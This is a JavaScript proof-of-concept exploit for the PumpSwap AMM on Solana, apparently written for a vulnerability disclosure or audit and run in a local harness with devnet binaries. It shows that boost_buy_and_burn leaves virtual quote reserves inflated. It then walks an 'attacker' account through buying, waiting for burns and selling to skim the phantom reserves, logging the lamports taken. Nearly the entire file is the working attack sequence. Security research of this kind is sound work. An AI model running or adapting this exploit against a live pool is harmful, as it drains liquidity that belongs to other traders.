// PoC: PumpSwap boost_buy_and_burn does not decrement virtual_quote_reserves.
// Effective reserves (vault + virtual) exceed real backing (vault + boost vault)
// by the cumulative burned amount. Sellers extract the phantom quote.
//
// Run: node poc_boost_phantom.js   (from harness dir; uses devnet program binaries in ../programs/)
const { setup, BN, pda, ata, WSOL, AMM_ID } = require("./lib");
const { migrateAccounts } = require("./builders");
const { Transaction, SystemProgram } = require("@solana/web3.js");
const spl = require("@solana/spl-token");

async function wrapSol(H, user, lamports) {
  const wAta = await H.ensureAta(user.publicKey, WSOL, spl.TOKEN_PROGRAM_ID, user);
  await H.send(new Transaction().add(
    SystemProgram.transfer({ fromPubkey: user.publicKey, toPubkey: wAta, lamports }),
    spl.createSyncNativeInstruction(wAta)), [user]);
  return wAta;
}

(async () => {
  const H = await setup(); // loads devnet pump/pump_fees/pump_amm binaries into bankrun
  const { pump, amm, K } = H;
  const user = K.user, attacker = K.attacker;
  await H.ensureAta(K.buybackRecipients[0].publicKey, WSOL, spl.TOKEN_PROGRAM_ID, K.admin);

  // enable boost, boost authority = admin (mirrors production: boost_enabled=1)
  let ix = await amm.methods.setBoostAuthority().accounts({
    admin: K.admin.publicKey, globalConfig: H.ammGlobalConfig,
    boostAuthority: K.admin.publicKey, systemProgram: SystemProgram.programId,
  }).instruction();
  await H.trySend(new Transaction().add(H.cu(), ix), [K.admin]);
  ix = await amm.methods.toggleBoost(true).accounts({
    admin: K.admin.publicKey, globalConfig: H.ammGlobalConfig,
  }).instruction();
  await H.trySend(new Transaction().add(H.cu(), ix), [K.admin]);

  // create coin, complete curve, migrate WITH boost accounts (boost allocated at migration)
  const c = await H.makeCoin();
  await H.ensureAta(user.publicKey, c.mint.publicKey, spl.TOKEN_2022_PROGRAM_ID, user);
  const cAccs = H.v3Accounts(c.mint.publicKey, c.bc, user.publicKey,
    ata(user.publicKey, c.mint.publicKey, spl.TOKEN_2022_PROGRAM_ID));
  ix = await pump.methods.buyExactQuoteInV3(new BN("120000000000"), new BN(1), { 0: false }).accounts(cAccs).instruction();
  await H.trySend(new Transaction().add(H.cu(), ix), [user]);
  const ma = migrateAccounts(H, c.mint.publicKey, c.bc, user.publicKey);
  const pool = ma._pool;
  const boostAuth = pda([Buffer.from("boost_vault"), pool.toBuffer()], AMM_ID);
  const boostVault = ata(boostAuth, WSOL, spl.TOKEN_PROGRAM_ID);
  ix = await pump.methods.migrateV2().accounts(ma).remainingAccounts([
    { pubkey: boostAuth, isSigner: false, isWritable: true },
    { pubkey: boostVault, isSigner: false, isWritable: true },
  ]).instruction();
  await H.trySend(new Transaction().add(H.cu(1_400_000), ix), [user]);

  const qVault = ata(pool, WSOL, spl.TOKEN_PROGRAM_ID);
  const bVault = ata(pool, c.mint.publicKey, spl.TOKEN_2022_PROGRAM_ID);
  const mkA2 = (u) => ({
    pool, user: u.publicKey, globalConfig: H.ammGlobalConfig, baseMint: c.mint.publicKey, quoteMint: WSOL,
    userBaseTokenAccount: ata(u.publicKey, c.mint.publicKey, spl.TOKEN_2022_PROGRAM_ID),
    userQuoteTokenAccount: ata(u.publicKey, WSOL, spl.TOKEN_PROGRAM_ID),
    poolBaseTokenAccount: bVault, poolQuoteTokenAccount: qVault,
    baseTokenProgram: spl.TOKEN_2022_PROGRAM_ID, quoteTokenProgram: spl.TOKEN_PROGRAM_ID,
    systemProgram: SystemProgram.programId,
    userVolumeAccumulator: H.userVolumeAccumulator(AMM_ID, u.publicKey),
    feeConfig: H.ammFeeConfig,
    buybackFeeRecipient: ata(K.buybackRecipients[0].publicKey, WSOL, spl.TOKEN_PROGRAM_ID),
    eventAuthority: H.eventAuthority(AMM_ID), program: AMM_ID,
  });
  await wrapSol(H, attacker, 30_000_000_000);
  await H.ensureAta(attacker.publicKey, c.mint.publicKey, spl.TOKEN_2022_PROGRAM_ID, attacker);

  let p = await H.poolState(pool);
  console.log(`[1] after migration: quoteVault=${await H.tokenBal(qVault)} boostVault=${await H.tokenBal(boostVault)} virtual=${p.virtualQuoteReserves}`);
  console.log(`    invariant holds: virtual == boostVault - fees (${p.virtualQuoteReserves} == ${(await H.tokenBal(boostVault)) - BigInt(p.protocolFees.toString()) - BigInt(p.creatorFees.toString())})`);

  // attacker buys base BEFORE burns
  const a2A = mkA2(attacker);
  ix = await amm.methods.buyExactQuoteInV2(new BN("10000000000"), new BN(1)).accounts(a2A).instruction();
  await H.trySend(new Transaction().add(H.cu(), ix), [attacker]);
  const atkBase = await H.tokenBal(a2A.userBaseTokenAccount);
  console.log(`[2] attacker bought base with 10 SOL: base=${atkBase}`);

  // boost authority performs 4 routine burns of 2 SOL
  for (let i = 0; i < 4; i++) {
    ix = await amm.methods.boostBuyAndBurn(new BN(2_000_000_000), new BN(0)).accounts({
      pool, authority: K.admin.publicKey, globalConfig: H.ammGlobalConfig,
      baseMint: c.mint.publicKey, quoteMint: WSOL,
      poolBaseTokenAccount: bVault, poolQuoteTokenAccount: qVault,
      boostVaultAuthority: boostAuth, boostVault,
      baseTokenProgram: spl.TOKEN_2022_PROGRAM_ID, quoteTokenProgram: spl.TOKEN_PROGRAM_ID,
    }).instruction();
    await H.trySend(new Transaction().add(H.cu(), ix), [K.admin]);
  }
  p = await H.poolState(pool);
  const qv = await H.tokenBal(qVault), bv = await H.tokenBal(boostVault), bBal = await H.tokenBal(bVault);
  const virt = BigInt(p.virtualQuoteReserves.toString());
  const fees = BigInt(p.protocolFees.toString()) + BigInt(p.creatorFees.toString());
  console.log(`[3] after 4 burns (8 SOL): quoteVault=${qv} boostVault=${bv} virtual=${virt} fees=${fees}`);
  console.log(`    BUG: virtual should be boostVault-fees=${bv - fees}; phantom=${virt - (bv - fees)}`);
  console.log(`    effective=${qv + virt} backing=${qv + bv} overcount=${(qv + virt) - (qv + bv)}`);

  // attacker sells all base — payout priced on inflated effective reserves
  const atkQ0 = await H.tokenBal(a2A.userQuoteTokenAccount);
  ix = await amm.methods.sellV2(new BN(atkBase.toString()), new BN(0)).accounts(a2A).instruction();
  await H.trySend(new Transaction().add(H.cu(), ix), [attacker]);
  const atkGot = (await H.tokenBal(a2A.userQuoteTokenAccount)) - atkQ0;
  const grossActual = atkBase * (qv + virt) / (bBal + atkBase);
  const grossFair = atkBase * (qv + (bv - fees)) / (bBal + atkBase);
  console.log(`[4] attacker sold all base: received=${atkGot} (spent 10,000,000,000)`);
  console.log(`    gross payout at actual (phantom) reserves=${grossActual}`);
  console.log(`    gross payout at fair (backing) reserves=${grossFair}`);
  console.log(`    phantom skim extracted=${grossActual - grossFair} lamports`);
})().catch((e) => { console.error(e); process.exit(1); });
